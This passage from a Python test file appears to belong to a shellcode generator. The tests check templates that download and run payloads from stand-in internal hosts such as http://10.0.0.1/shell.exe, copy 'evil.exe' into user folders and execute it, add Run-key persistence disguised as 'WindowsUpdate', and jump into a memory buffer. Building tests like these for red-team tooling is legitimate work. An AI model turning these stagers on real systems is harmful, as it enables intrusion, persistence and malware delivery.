        success_block = next(b for b in w.blocks if b.name == "success")
        ops = [type(op).__name__ for op in success_block.operations]
        assert "CallAPI" in ops
        call = next(op for op in success_block.operations if hasattr(op, "api_name"))
        assert call.api_name == "ExitProcess"

    def test_terminate_process_uses_pseudo_handle(self, builder):
        _, build_fn = builder
        w = build_fn(exit_strategy=ExitStrategy.TERMINATE_PROCESS)
        success_block = next(b for b in w.blocks if b.name == "success")
        call = next(op for op in success_block.operations if hasattr(op, "api_name"))
        assert call.api_name == "TerminateProcess"
        assert call.arguments[0].value == 0xFFFFFFFF

    def test_thread_only_has_no_api_call(self, builder):
        _, build_fn = builder
        w = build_fn(exit_strategy=ExitStrategy.THREAD_ONLY)
        success_block = next(b for b in w.blocks if b.name == "success")
        ops = [type(op).__name__ for op in success_block.operations]
        assert "CallAPI" not in ops
        assert "Terminate" in ops

    def test_terminate_process_fail_uses_exit_code_1(self, builder):
        _, build_fn = builder
        w = build_fn(exit_strategy=ExitStrategy.TERMINATE_PROCESS)
        fail_block = next(b for b in w.blocks if b.name == "fail")
        call = next(op for op in fail_block.operations if hasattr(op, "api_name"))
        assert call.arguments[1].value == 1


class TestExitStrategyAssembly:
    """Verify exit strategies produce correct lowered assembly."""

    def test_terminate_process_in_assembly(self, manifest_dir, monkeypatch):
        from emitrion.build import build
        monkeypatch.setenv("SOURCE_DATE_EPOCH", "0")
        config = TemplateConfig(
            src_path=r"C:\a.txt",
            dst_path=r"C:\b.txt",
            exit_strategy="terminate_process",
        )
        result = build(
            str(manifest_dir / "ir_copy_file.yaml"),
            template_name="ir_copy_file",
            config=config,
            out_dir="/dev/null",
            assemble=False,
        )
        assert "TerminateProcess" in result.asm
        assert "0xffffffff" in result.asm.lower()

    def test_thread_only_hangs_without_exit_call(self, manifest_dir, monkeypatch):

        from emitrion.build import build
        monkeypatch.setenv("SOURCE_DATE_EPOCH", "0")
        config = TemplateConfig(
            src_path=r"C:\a.txt",
            dst_path=r"C:\b.txt",
            exit_strategy="thread_only",
        )
        result = build(
            str(manifest_dir / "ir_copy_file.yaml"),
            template_name="ir_copy_file",
            config=config,
            out_dir="/dev/null",
            assemble=False,
        )
        success_start = result.asm.index("wf_success:")
        fail_start = result.asm.index("wf_fail:", success_start)
        success_body = result.asm[success_start:fail_start]
        assert "jmp" in success_body
        assert "call" not in success_body


# ---------------------------------------------------------------------------
# Move file workflow (standalone)
# ---------------------------------------------------------------------------


class TestMoveFileWorkflow:
    def test_workflow_is_valid(self):
        from emitrion.workflow.validator import validate
        w = build_move_file_workflow()
        result = validate(w)
        assert result.valid, result.errors

    def test_workflow_has_three_blocks(self):
        w = build_move_file_workflow()
        assert len(w.blocks) == 3
        names = {b.name for b in w.blocks}
        assert names == {"entry", "success", "fail"}


class TestMoveFileTemplate:
    def test_probe_slots_finds_apis(self):
        tmpl = IRMoveFileTemplate()
        config = TemplateConfig(src_path=r"C:\a.txt", dst_path=r"C:\b.txt")
        slots = tmpl.probe_slots(config)
        assert "MoveFileA" in slots
        assert "ExitProcess" in slots

    def test_probe_slots_finds_strings(self):
        tmpl = IRMoveFileTemplate()
        config = TemplateConfig(src_path=r"C:\a.txt", dst_path=r"C:\b.txt")
        slots = tmpl.probe_slots(config)
        assert "src_path" in slots
        assert "dst_path" in slots


class TestMoveFileLowering:
    @pytest.fixture
    def lowered_asm(self, manifest_dir):
        from emitrion.build import build
        result = build(
            str(manifest_dir / "move_file.yaml"),
            template_name="ir_move_file",
            out_dir="/dev/null",
            assemble=False,
        )
        return result.asm

    def test_contains_workflow_labels(self, lowered_asm):
        assert "wf_entry:" in lowered_asm
        assert "wf_success:" in lowered_asm
        assert "wf_fail:" in lowered_asm

    def test_contains_movefile_call(self, lowered_asm):
        assert "MoveFileA" in lowered_asm

    def test_contains_exit_process(self, lowered_asm):
        assert "ExitProcess" in lowered_asm

    def test_no_winexec(self, lowered_asm):
        assert "WinExec" not in lowered_asm


class TestMoveFileEndToEnd:
    def test_build_produces_assembly(self, manifest_dir, tmp_path, monkeypatch):
        from emitrion.build import build
        monkeypatch.setenv("SOURCE_DATE_EPOCH", "0")
        result = build(
            str(manifest_dir / "move_file.yaml"),
            template_name="ir_move_file",
            out_dir=str(tmp_path),
            assemble=False,
        )
        assert result.asm
        assert result.contract_md


# ---------------------------------------------------------------------------
# Get username workflow
# ---------------------------------------------------------------------------


class TestGetUsernameWorkflow:
    def test_workflow_is_valid(self):
        from emitrion.workflow.validator import validate
        w = build_get_username_workflow()
        result = validate(w)
        assert result.valid, result.errors

    def test_workflow_has_four_blocks(self):
        w = build_get_username_workflow()
        assert len(w.blocks) == 4
        names = {b.name for b in w.blocks}
        assert names == {"entry", "run_command", "success", "fail"}


class TestGetUsernameTemplate:
    def test_probe_slots_finds_apis(self):
        tmpl = IRGetUsernameTemplate()
        config = TemplateConfig(command="whoami")
        slots = tmpl.probe_slots(config)
        assert "GetUserNameA" in slots
        assert "LoadLibraryA" in slots
        assert "WinExec" in slots

    def test_probe_slots_finds_structs(self):
        tmpl = IRGetUsernameTemplate()
        config = TemplateConfig()
        structs = tmpl.probe_structs(config)
        assert "username_buf" in structs
        assert structs["username_buf"] == "CHAR_BUFFER_128"


class TestGetUsernameLowering:
    @pytest.fixture
    def lowered_asm(self, manifest_dir):
        from emitrion.build import build
        result = build(
            str(manifest_dir / "get_username.yaml"),
            template_name="ir_get_username",
            out_dir="/dev/null",
            assemble=False,
        )
        return result.asm

    def test_contains_workflow_labels(self, lowered_asm):
        assert "wf_entry:" in lowered_asm
        assert "wf_run_command:" in lowered_asm

    def test_contains_getusername_call(self, lowered_asm):
        assert "GetUserNameA" in lowered_asm

    def test_contains_loadlibrary_for_advapi(self, lowered_asm):
        assert "advapi32.dll" in lowered_asm
        assert "LoadLibraryA" in lowered_asm

    def test_contains_store_local(self, lowered_asm):
        assert "username_len" in lowered_asm


class TestGetUsernameEndToEnd:
    def test_build_produces_assembly(self, manifest_dir, tmp_path, monkeypatch):
        from emitrion.build import build
        monkeypatch.setenv("SOURCE_DATE_EPOCH", "0")
        result = build(
            str(manifest_dir / "get_username.yaml"),
            template_name="ir_get_username",
            out_dir=str(tmp_path),
            assemble=False,
        )
        assert result.asm
        assert result.contract_md


# ---------------------------------------------------------------------------
# HTTP download workflow
# ---------------------------------------------------------------------------


class TestHttpDownloadWorkflow:
    def test_workflow_is_valid(self):
        from emitrion.workflow.validator import validate
        w = build_http_download_workflow()
        result = validate(w)
        assert result.valid, result.errors

    def test_workflow_block_count(self):
        w = build_http_download_workflow()
        names = {b.name for b in w.blocks}
        assert "entry" in names
        assert "open_url" in names
        assert "alloc_buffer" in names
        assert "read_loop" in names
        assert "close_handles" in names
        assert "write_file" in names
        assert "do_write" in names
        assert "exec_payload" in names


class TestHttpDownloadTemplate:
    def test_probe_slots_finds_apis(self):
        tmpl = IRHttpDownloadTemplate()
        config = TemplateConfig(url="http://10.0.0.1/test.exe")
        slots = tmpl.probe_slots(config)
        assert "InternetOpenA" in slots
        assert "InternetOpenUrlA" in slots
        assert "InternetReadFile" in slots
        assert "InternetCloseHandle" in slots
        assert "VirtualAlloc" in slots
        assert "CreateFileA" in slots
        assert "WriteFile" in slots
        assert "WinExec" in slots

    def test_probe_strings_finds_url(self):
        tmpl = IRHttpDownloadTemplate()
        config = TemplateConfig(url="http://10.0.0.1/payload.bin")
        strings = tmpl.probe_strings(config)
        assert "url" in strings
        assert strings["url"] == "http://10.0.0.1/payload.bin"


class TestHttpDownloadLowering:
    @pytest.fixture
    def lowered_asm(self, manifest_dir):
        from emitrion.build import build
        result = build(
            str(manifest_dir / "http_download.yaml"),
            template_name="ir_http_download",
            out_dir="/dev/null",
            assemble=False,
        )
        return result.asm

    def test_contains_workflow_labels(self, lowered_asm):
        assert "wf_entry:" in lowered_asm
        assert "wf_open_url:" in lowered_asm
        assert "wf_read_loop:" in lowered_asm
        assert "wf_write_file:" in lowered_asm

    def test_contains_wininet_calls(self, lowered_asm):
        assert "InternetOpenA" in lowered_asm
        assert "InternetOpenUrlA" in lowered_asm
        assert "InternetReadFile" in lowered_asm

    def test_contains_file_write(self, lowered_asm):
        assert "CreateFileA" in lowered_asm
        assert "WriteFile" in lowered_asm

    def test_contains_winexec(self, lowered_asm):
        assert "WinExec" in lowered_asm


class TestHttpDownloadEndToEnd:
    def test_build_produces_assembly(self, manifest_dir, tmp_path, monkeypatch):
        from emitrion.build import build
        monkeypatch.setenv("SOURCE_DATE_EPOCH", "0")
        result = build(
            str(manifest_dir / "http_download.yaml"),
            template_name="ir_http_download",
            out_dir=str(tmp_path),
            assemble=False,
        )
        assert result.asm
        assert result.contract_md
        assert "wininet.dll" in result.asm


# ---------------------------------------------------------------------------
# CallBuffer IR node lowering (x86)
# ---------------------------------------------------------------------------


class TestCallBufferLowering:
    def test_call_buffer_emits_jmp(self):
        from emitrion.stack_alloc import Slot, StackLayout
        from emitrion.workflow.x86_backend import _LoweringContext

        layout = StackLayout([
            Slot(name="virt_buf", offset=0x90, size=4, category="variable"),
        ])
        ctx = _LoweringContext(layout, set(), None)
        op = CallBuffer("virt_buf")
        lines = ctx._lower_call_buffer(op)
        asm = "\n".join(lines)
        assert "jmp  eax" in asm
        assert "virt_buf" in asm

    def test_call_buffer_loads_from_stack(self):
        from emitrion.stack_alloc import Slot, StackLayout
        from emitrion.workflow.x86_backend import _LoweringContext

        layout = StackLayout([
            Slot(name="buf", offset=0x88, size=4, category="variable"),
        ])
        ctx = _LoweringContext(layout, set(), None)
        op = CallBuffer("buf")
        lines = ctx._lower_call_buffer(op)
        asm = "\n".join(lines)
        assert "ebp" in asm
        assert "jmp  eax" in asm

    def test_call_buffer_is_terminal(self):
        from emitrion.workflow.x86_backend import _is_terminal

        block = Block("exec", (
            CallBuffer("buf"),
        ))
        assert _is_terminal(block) is True

    def test_terminate_still_terminal(self):
        from emitrion.workflow.x86_backend import _is_terminal

        block = Block("done", (
            Terminate(),
        ))
        assert _is_terminal(block) is True

    def test_non_terminal_block(self):
        from emitrion.workflow.x86_backend import _is_terminal
        from emitrion.workflow.ir import Jump

        block = Block("mid", (
            Jump("next"),
        ))
        assert _is_terminal(block) is False

    def test_call_buffer_in_full_workflow(self):
        from emitrion.stack_alloc import Slot, StackLayout
        from emitrion.workflow.x86_backend import lower_workflow

        layout = StackLayout([
            Slot(name="buf", offset=0x88, size=4, category="variable"),
        ])
        w = Workflow(
            name="stager_test",
            entry="entry",
            blocks=(
                Block("entry", (
                    CallBuffer("buf"),
                )),
            ),
        )
        asm = lower_workflow(w, layout, {0x00})
        assert "jmp  eax" in asm
        assert "wf_entry:" in asm


# ---------------------------------------------------------------------------
# Copy to user directory workflow
# ---------------------------------------------------------------------------


class TestCopyToUserdirWorkflow:
    def test_workflow_is_valid(self):
        from emitrion.workflow.validator import validate
        w = build_copy_to_userdir_workflow()
        result = validate(w)
        assert result.valid, result.errors

    def test_workflow_has_expected_blocks(self):
        w = build_copy_to_userdir_workflow()
        names = {b.name for b in w.blocks}
        assert "entry" in names
        assert "build_path" in names
        assert "use_path" in names
        assert "run_payload" in names
        assert "success" in names
        assert "fail" in names

    def test_workflow_with_custom_params(self):
        from emitrion.workflow.validator import validate
        w = build_copy_to_userdir_workflow(
            src_path=r"C:\temp\evil.exe",
            path_prefix=r"C:\Users" + "\\",
            path_suffix=r"\AppData\Local\evil.exe",
        )
        result = validate(w)
        assert result.valid, result.errors


class TestCopyToUserdirTemplate:
    def test_probe_slots_finds_apis(self):
        tmpl = IRCopyToUserdirTemplate()
        config = TemplateConfig(
            src_path=r"\\server\share\p.exe",
            path_prefix=r"C:\Users" + "\\",
            path_suffix=r"\Desktop\p.exe",
        )
        slots = tmpl.probe_slots(config)
        assert "GetUserNameA" in slots
        assert "lstrcpyA" in slots
        assert "lstrcatA" in slots
        assert "CopyFileA" in slots
        assert "WinExec" in slots
        assert "LoadLibraryA" in slots

    def test_probe_slots_finds_structs(self):
        tmpl = IRCopyToUserdirTemplate()
        config = TemplateConfig()
        slots = tmpl.probe_slots(config)
        assert "username_buf" in slots
        assert "dest_path_buf" in slots

    def test_probe_slots_finds_strings(self):
        tmpl = IRCopyToUserdirTemplate()
        config = TemplateConfig()
        slots = tmpl.probe_slots(config)
        assert "advapi_dll" in slots
        assert "path_prefix" in slots
        assert "path_suffix" in slots
        assert "src_path" in slots

    def test_cheatsheet(self):
        tmpl = IRCopyToUserdirTemplate()
        config = TemplateConfig(
            src_path=r"\\srv\s\p.exe",
            path_prefix=r"C:\Users" + "\\",
            path_suffix=r"\Desktop\p.exe",
        )
        sheet = tmpl.cheatsheet(config)
        labels = [s[0] for s in sheet]
        assert "Source path" in labels
        assert "Destination pattern" in labels


class TestCopyToUserdirLowering:
    @pytest.fixture
    def lowered_asm(self, manifest_dir):
        from emitrion.build import build
        config = TemplateConfig(
            src_path=r"\\192.168.1.10\share\payload.exe",
            path_prefix=r"C:\Users" + "\\",
            path_suffix=r"\Desktop\payload.exe",
        )
        result = build(
            str(manifest_dir / "copy_to_userdir.yaml"),
            template_name="ir_copy_to_userdir",
            config=config,
            out_dir="/dev/null",
            assemble=False,
        )
        return result.asm

    def test_contains_workflow_labels(self, lowered_asm):
        assert "wf_entry:" in lowered_asm
        assert "wf_build_path:" in lowered_asm
        assert "wf_use_path:" in lowered_asm
        assert "wf_run_payload:" in lowered_asm

    def test_contains_getusername_call(self, lowered_asm):
        assert "GetUserNameA" in lowered_asm

    def test_contains_lstrcpy_lstrcata(self, lowered_asm):
        assert "lstrcpyA" in lowered_asm
        assert "lstrcatA" in lowered_asm

    def test_contains_copyfile_call(self, lowered_asm):
        assert "CopyFileA" in lowered_asm

    def test_contains_winexec_call(self, lowered_asm):
        assert "WinExec" in lowered_asm

    def test_contains_loadlibrary_for_advapi(self, lowered_asm):
        assert "LoadLibraryA" in lowered_asm


class TestCopyToUserdirEndToEnd:
    def test_build_produces_assembly(self, manifest_dir, tmp_path):
        from emitrion.build import build
        config = TemplateConfig(
            src_path=r"\\192.168.1.10\share\payload.exe",
            path_prefix=r"C:\Users" + "\\",
            path_suffix=r"\Desktop\payload.exe",
        )
        result = build(
            str(manifest_dir / "copy_to_userdir.yaml"),
            template_name="ir_copy_to_userdir",
            config=config,
            out_dir=str(tmp_path),
            assemble=False,
        )
        assert result.asm
        assert "main:" in result.asm
        assert result.contract_md
        assert "GetUserNameA" in result.contract_md
        assert "CopyFileA" in result.contract_md


# ---------------------------------------------------------------------------
# Move to user directory workflow
# ---------------------------------------------------------------------------


class TestMoveToUserdirWorkflow:
    def test_workflow_is_valid(self):
        from emitrion.workflow.validator import validate
        w = build_move_to_userdir_workflow()
        result = validate(w)
        assert result.valid, result.errors

    def test_workflow_has_expected_blocks(self):
        w = build_move_to_userdir_workflow()
        names = {b.name for b in w.blocks}
        assert "entry" in names
        assert "build_path" in names
        assert "use_path" in names
        assert "run_payload" in names

    def test_workflow_with_custom_params(self):
        from emitrion.workflow.validator import validate
        w = build_move_to_userdir_workflow(
            src_path=r"C:\temp\evil.exe",
            path_suffix=r"\AppData\Local\evil.exe",
        )
        result = validate(w)
        assert result.valid, result.errors


class TestMoveToUserdirTemplate:
    def test_probe_slots_finds_apis(self):
        tmpl = IRMoveToUserdirTemplate()
        config = TemplateConfig()
        slots = tmpl.probe_slots(config)
        assert "GetUserNameA" in slots
        assert "lstrcpyA" in slots
        assert "lstrcatA" in slots
        assert "MoveFileA" in slots
        assert "WinExec" in slots

    def test_probe_slots_finds_structs(self):
        tmpl = IRMoveToUserdirTemplate()
        config = TemplateConfig()
        slots = tmpl.probe_slots(config)
        assert "username_buf" in slots
        assert "dest_path_buf" in slots

    def test_cheatsheet(self):
        tmpl = IRMoveToUserdirTemplate()
        config = TemplateConfig()
        sheet = tmpl.cheatsheet(config)
        labels = [s[0] for s in sheet]
        assert any("moved" in l.lower() or "source" in l.lower() for l in labels)


class TestMoveToUserdirLowering:
    @pytest.fixture
    def lowered_asm(self, manifest_dir):
        from emitrion.build import build
        config = TemplateConfig(
            src_path=r"\\192.168.1.10\share\payload.exe",
            path_prefix=r"C:\Users" + "\\",
            path_suffix=r"\Desktop\payload.exe",
        )
        result = build(
            str(manifest_dir / "move_to_userdir.yaml"),
            template_name="ir_move_to_userdir",
            config=config,
            out_dir="/dev/null",
            assemble=False,
        )
        return result.asm

    def test_contains_workflow_labels(self, lowered_asm):
        assert "wf_entry:" in lowered_asm
        assert "wf_build_path:" in lowered_asm
        assert "wf_use_path:" in lowered_asm

    def test_contains_getusername_call(self, lowered_asm):
        assert "GetUserNameA" in lowered_asm

    def test_contains_movefile_call(self, lowered_asm):
        assert "MoveFileA" in lowered_asm

    def test_contains_lstrcpy_lstrcata(self, lowered_asm):
        assert "lstrcpyA" in lowered_asm
        assert "lstrcatA" in lowered_asm

    def test_contains_winexec_call(self, lowered_asm):
        assert "WinExec" in lowered_asm


class TestMoveToUserdirEndToEnd:
    def test_build_produces_assembly(self, manifest_dir, tmp_path):
        from emitrion.build import build
        config = TemplateConfig(
            src_path=r"\\192.168.1.10\share\payload.exe",
            path_prefix=r"C:\Users" + "\\",
            path_suffix=r"\Desktop\payload.exe",
        )
        result = build(
            str(manifest_dir / "move_to_userdir.yaml"),
            template_name="ir_move_to_userdir",
            config=config,
            out_dir=str(tmp_path),
            assemble=False,
        )
        assert result.asm
        assert "main:" in result.asm
        assert result.contract_md
        assert "MoveFileA" in result.contract_md


# ---------------------------------------------------------------------------
# HTTP download to user directory workflow
# ---------------------------------------------------------------------------


class TestHttpDownloadToUserdirWorkflow:
    def test_workflow_is_valid(self):
        from emitrion.workflow.validator import validate
        w = build_http_download_to_userdir_workflow()
        result = validate(w)
        assert result.valid, result.errors

    def test_workflow_has_expected_blocks(self):
        w = build_http_download_to_userdir_workflow()
        names = {b.name for b in w.blocks}
        assert "entry" in names
        assert "build_path" in names
        assert "use_path" in names
        assert "open_url" in names
        assert "alloc_buffer" in names

    def test_workflow_with_custom_params(self):
        from emitrion.workflow.validator import validate
        w = build_http_download_to_userdir_workflow(
            url="http://10.0.0.1/shell.exe",
            path_suffix=r"\Downloads\shell.exe",
        )
        result = validate(w)
        assert result.valid, result.errors


class TestHttpDownloadToUserdirTemplate:
    def test_probe_slots_finds_apis(self):
        tmpl = IRHttpDownloadToUserdirTemplate()
        config = TemplateConfig(url="http://10.0.0.1/p.exe")
        slots = tmpl.probe_slots(config)
        assert "GetUserNameA" in slots
        assert "lstrcpyA" in slots
        assert "lstrcatA" in slots
        assert "InternetOpenA" in slots
        assert "InternetOpenUrlA" in slots
        assert "InternetReadFile" in slots
        assert "CreateFileA" in slots
        assert "WriteFile" in slots
        assert "WinExec" in slots

    def test_probe_slots_finds_structs(self):
        tmpl = IRHttpDownloadToUserdirTemplate()
        config = TemplateConfig(url="http://10.0.0.1/p.exe")
        slots = tmpl.probe_slots(config)
        assert "username_buf" in slots
        assert "dest_path_buf" in slots

    def test_cheatsheet(self):
        tmpl = IRHttpDownloadToUserdirTemplate()
        config = TemplateConfig(url="http://10.0.0.1/p.exe")
        sheet = tmpl.cheatsheet(config)
        labels = [s[0] for s in sheet]
        assert any("url" in l.lower() or "download" in l.lower() for l in labels)


class TestHttpDownloadToUserdirLowering:
    @pytest.fixture
    def lowered_asm(self, manifest_dir):
        from emitrion.build import build
        config = TemplateConfig(
            url="http://192.168.1.10/payload.exe",
            path_prefix=r"C:\Users" + "\\",
            path_suffix=r"\Desktop\payload.exe",
        )
        result = build(
            str(manifest_dir / "http_download_to_userdir.yaml"),
            template_name="ir_http_download_to_userdir",
            config=config,
            out_dir="/dev/null",
            assemble=False,
        )
        return result.asm

    def test_contains_workflow_labels(self, lowered_asm):
        assert "wf_entry:" in lowered_asm
        assert "wf_build_path:" in lowered_asm
        assert "wf_use_path:" in lowered_asm

    def test_contains_getusername_call(self, lowered_asm):
        assert "GetUserNameA" in lowered_asm

    def test_contains_lstrcpy_lstrcata(self, lowered_asm):
        assert "lstrcpyA" in lowered_asm
        assert "lstrcatA" in lowered_asm

    def test_contains_internet_apis(self, lowered_asm):
        assert "InternetOpenA" in lowered_asm
        assert "InternetOpenUrlA" in lowered_asm
        assert "InternetReadFile" in lowered_asm

    def test_contains_file_write_apis(self, lowered_asm):
        assert "CreateFileA" in lowered_asm
        assert "WriteFile" in lowered_asm

    def test_contains_winexec(self, lowered_asm):
        assert "WinExec" in lowered_asm

    def test_contains_loadlibrary(self, lowered_asm):
        assert "LoadLibraryA" in lowered_asm


class TestHttpDownloadToUserdirEndToEnd:
    def test_build_produces_assembly(self, manifest_dir, tmp_path):
        from emitrion.build import build
        config = TemplateConfig(
            url="http://192.168.1.10/payload.exe",
            path_prefix=r"C:\Users" + "\\",
            path_suffix=r"\Desktop\payload.exe",
        )
        result = build(
            str(manifest_dir / "http_download_to_userdir.yaml"),
            template_name="ir_http_download_to_userdir",
            config=config,
            out_dir=str(tmp_path),
            assemble=False,
        )
        assert result.asm
        assert "main:" in result.asm
        assert result.contract_md
        assert "GetUserNameA" in result.contract_md
        assert "InternetOpenA" in result.contract_md


# ---------------------------------------------------------------------------
# URL download (single-call via URLDownloadToFileA)
# ---------------------------------------------------------------------------


class TestUrlDownloadWorkflow:
    def test_workflow_is_valid(self):
        from emitrion.workflow.validator import validate
        w = build_url_download_workflow()
        result = validate(w)
        assert result.valid, result.errors

    def test_workflow_has_expected_blocks(self):
        w = build_url_download_workflow()
        names = {b.name for b in w.blocks}
        assert "entry" in names
        assert "run_payload" in names
        assert "success" in names
        assert "fail" in names

    def test_workflow_with_custom_params(self):
        from emitrion.workflow.validator import validate
        w = build_url_download_workflow(
            url="http://10.0.0.1/shell.exe",
            dst_path=r"C:\temp\shell.exe",
        )
        result = validate(w)
        assert result.valid, result.errors


class TestUrlDownloadTemplate:
    def test_probe_slots_finds_apis(self):
        tmpl = IRUrlDownloadTemplate()
        config = TemplateConfig(url="http://10.0.0.1/p.exe", dst_path=r"C:\p.exe")
        slots = tmpl.probe_slots(config)
        assert "URLDownloadToFileA" in slots
        assert "LoadLibraryA" in slots
        assert "WinExec" in slots

    def test_probe_slots_finds_strings(self):
        tmpl = IRUrlDownloadTemplate()
        config = TemplateConfig(url="http://10.0.0.1/p.exe", dst_path=r"C:\p.exe")
        slots = tmpl.probe_slots(config)
        assert "urlmon_dll" in slots
        assert "url" in slots
        assert "dst_path" in slots

    def test_cheatsheet(self):
        tmpl = IRUrlDownloadTemplate()
        config = TemplateConfig(url="http://10.0.0.1/p.exe", dst_path=r"C:\p.exe")
        sheet = tmpl.cheatsheet(config)
        labels = [s[0] for s in sheet]
        assert "Download URL" in labels
        assert "Destination path" in labels


class TestUrlDownloadLowering:
    @pytest.fixture
    def lowered_asm(self, manifest_dir):
        from emitrion.build import build
        config = TemplateConfig(
            url="http://192.168.1.10/payload.exe",
            dst_path=r"C:\Users\Public\payload.exe",
        )
        result = build(
            str(manifest_dir / "url_download.yaml"),
            template_name="ir_url_download",
            config=config,
            out_dir="/dev/null",
            assemble=False,
        )
        return result.asm

    def test_contains_workflow_labels(self, lowered_asm):
        assert "wf_entry:" in lowered_asm
        assert "wf_run_payload:" in lowered_asm

    def test_contains_url_download_call(self, lowered_asm):
        assert "URLDownloadToFileA" in lowered_asm

    def test_contains_loadlibrary(self, lowered_asm):
        assert "LoadLibraryA" in lowered_asm

    def test_contains_winexec(self, lowered_asm):
        assert "WinExec" in lowered_asm


class TestUrlDownloadEndToEnd:
    def test_build_produces_assembly(self, manifest_dir, tmp_path):
        from emitrion.build import build
        config = TemplateConfig(
            url="http://192.168.1.10/payload.exe",
            dst_path=r"C:\Users\Public\payload.exe",
        )
        result = build(
            str(manifest_dir / "url_download.yaml"),
            template_name="ir_url_download",
            config=config,
            out_dir=str(tmp_path),
            assemble=False,
        )
        assert result.asm
        assert "main:" in result.asm
        assert result.contract_md
        assert "URLDownloadToFileA" in result.contract_md


# ---------------------------------------------------------------------------
# URL download to user directory
# ---------------------------------------------------------------------------


class TestUrlDownloadToUserdirWorkflow:
    def test_workflow_is_valid(self):
        from emitrion.workflow.validator import validate
        w = build_url_download_to_userdir_workflow()
        result = validate(w)
        assert result.valid, result.errors

    def test_workflow_has_expected_blocks(self):
        w = build_url_download_to_userdir_workflow()
        names = {b.name for b in w.blocks}
        assert "entry" in names
        assert "build_path" in names
        assert "use_path" in names
        assert "run_payload" in names


class TestUrlDownloadToUserdirTemplate:
    def test_probe_slots_finds_apis(self):
        tmpl = IRUrlDownloadToUserdirTemplate()
        config = TemplateConfig(url="http://10.0.0.1/p.exe")
        slots = tmpl.probe_slots(config)
        assert "GetUserNameA" in slots
        assert "lstrcpyA" in slots
        assert "lstrcatA" in slots
        assert "URLDownloadToFileA" in slots
        assert "WinExec" in slots

    def test_probe_slots_finds_structs(self):
        tmpl = IRUrlDownloadToUserdirTemplate()
        config = TemplateConfig(url="http://10.0.0.1/p.exe")
        slots = tmpl.probe_slots(config)
        assert "username_buf" in slots
        assert "dest_path_buf" in slots


class TestUrlDownloadToUserdirLowering:
    @pytest.fixture
    def lowered_asm(self, manifest_dir):
        from emitrion.build import build
        config = TemplateConfig(
            url="http://192.168.1.10/payload.exe",
            path_prefix=r"C:\Users" + "\\",
            path_suffix=r"\Desktop\payload.exe",
        )
        result = build(
            str(manifest_dir / "url_download_to_userdir.yaml"),
            template_name="ir_url_download_to_userdir",
            config=config,
            out_dir="/dev/null",
            assemble=False,
        )
        return result.asm

    def test_contains_getusername(self, lowered_asm):
        assert "GetUserNameA" in lowered_asm

    def test_contains_lstrcpy_lstrcata(self, lowered_asm):
        assert "lstrcpyA" in lowered_asm
        assert "lstrcatA" in lowered_asm

    def test_contains_url_download(self, lowered_asm):
        assert "URLDownloadToFileA" in lowered_asm

    def test_contains_winexec(self, lowered_asm):
        assert "WinExec" in lowered_asm


class TestUrlDownloadToUserdirEndToEnd:
    def test_build_produces_assembly(self, manifest_dir, tmp_path):
        from emitrion.build import build
        config = TemplateConfig(
            url="http://192.168.1.10/payload.exe",
            path_prefix=r"C:\Users" + "\\",
            path_suffix=r"\Desktop\payload.exe",
        )
        result = build(
            str(manifest_dir / "url_download_to_userdir.yaml"),
            template_name="ir_url_download_to_userdir",
            config=config,
            out_dir=str(tmp_path),
            assemble=False,
        )
        assert result.asm
        assert "main:" in result.asm
        assert result.contract_md
        assert "URLDownloadToFileA" in result.contract_md
        assert "GetUserNameA" in result.contract_md


# ---------------------------------------------------------------------------
# Registry persistence (HKCU Run key)
# ---------------------------------------------------------------------------


class TestRegistryPersistenceWorkflow:
    def test_workflow_is_valid(self):
        from emitrion.workflow.validator import validate
        w = build_registry_persistence_workflow()
        result = validate(w)
        assert result.valid, result.errors

    def test_workflow_has_expected_blocks(self):
        w = build_registry_persistence_workflow()
        names = {b.name for b in w.blocks}
        assert "entry" in names
        assert "set_value" in names
        assert "success" in names
        assert "fail" in names

    def test_workflow_with_custom_params(self):
        from emitrion.workflow.validator import validate
        w = build_registry_persistence_workflow(
            exe_path=r"C:\Windows\Temp\svc.exe",
            reg_value_name="SvcHost",
        )
        result = validate(w)
        assert result.valid, result.errors


class TestRegistryPersistenceTemplate:
    def test_probe_slots_finds_apis(self):
        tmpl = IRRegistryPersistenceTemplate()
        config = TemplateConfig(exe_path=r"C:\p.exe")
        slots = tmpl.probe_slots(config)
        assert "RegOpenKeyExA" in slots
        assert "RegSetValueExA" in slots
        assert "RegCloseKey" in slots
        assert "lstrlenA" in slots
        assert "LoadLibraryA" in slots

    def test_probe_slots_finds_strings(self):
        tmpl = IRRegistryPersistenceTemplate()
        config = TemplateConfig(exe_path=r"C:\p.exe")
        slots = tmpl.probe_slots(config)
        assert "advapi_dll" in slots
        assert "reg_key_path" in slots
        assert "reg_value_name" in slots
        assert "exe_path" in slots

    def test_cheatsheet(self):
        tmpl = IRRegistryPersistenceTemplate()
        config = TemplateConfig(exe_path=r"C:\p.exe", reg_value_name="TestVal")
        sheet = tmpl.cheatsheet(config)
        labels = [s[0] for s in sheet]
        assert "Registry hive" in labels
        assert "Key path" in labels
        assert "Value name" in labels


class TestRegistryPersistenceLowering:
    @pytest.fixture
    def lowered_asm(self, manifest_dir):
        from emitrion.build import build
        config = TemplateConfig(
            exe_path=r"C:\Users\Public\payload.exe",
            reg_value_name="WindowsUpdate",
        )
        result = build(
            str(manifest_dir / "registry_persistence.yaml"),
            template_name="ir_registry_persistence",
            config=config,
            out_dir="/dev/null",
            assemble=False,
        )
        return result.asm

    def test_contains_workflow_labels(self, lowered_asm):
        assert "wf_entry:" in lowered_asm
        assert "wf_set_value:" in lowered_asm

    def test_contains_reg_apis(self, lowered_asm):
        assert "RegOpenKeyExA" in lowered_asm
        assert "RegSetValueExA" in lowered_asm
        assert "RegCloseKey" in lowered_asm

    def test_contains_lstrlen(self, lowered_asm):
        assert "lstrlenA" in lowered_asm

    def test_contains_loadlibrary(self, lowered_asm):
        assert "LoadLibraryA" in lowered_asm

    def test_contains_branching(self, lowered_asm):
        assert "test eax, eax" in lowered_asm


class TestRegistryPersistenceEndToEnd:
    def test_build_produces_assembly(self, manifest_dir, tmp_path):
        from emitrion.build import build
        config = TemplateConfig(
            exe_path=r"C:\Users\Public\payload.exe",
            reg_value_name="WindowsUpdate",
        )
        result = build(
            str(manifest_dir / "registry_persistence.yaml"),
            template_name="ir_registry_persistence",
            config=config,
            out_dir=str(tmp_path),
            assemble=False,
        )
        assert result.asm
        assert "main:" in result.asm
        assert result.contract_md
        assert "RegOpenKeyExA" in result.contract_md
        assert "RegSetValueExA" in result.contract_md


# ---------------------------------------------------------------------------
# URL download + MoveFileA + execute workflow
# ---------------------------------------------------------------------------


class TestUrlDownloadMoveExecWorkflow:
    def test_workflow_is_valid(self):
        from emitrion.workflow.validator import validate
